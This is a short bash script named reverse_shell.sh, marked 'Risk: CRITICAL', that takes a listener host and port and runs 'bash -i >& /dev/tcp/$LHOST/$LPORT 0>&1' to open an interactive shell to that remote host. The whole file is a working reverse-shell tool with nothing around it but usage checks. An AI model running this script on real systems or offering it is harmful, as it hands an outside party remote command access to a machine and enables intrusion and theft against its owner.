#!/bin/bash
# Bash Reverse Shell
# Usage: bash reverse_shell.sh <LHOST> <LPORT>
# Risk: CRITICAL

if [ $# -ne 2 ]; then
    echo "Usage: bash reverse_shell.sh <LHOST> <LPORT>"
    exit 1
fi

LHOST=$1
LPORT=$2

bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1
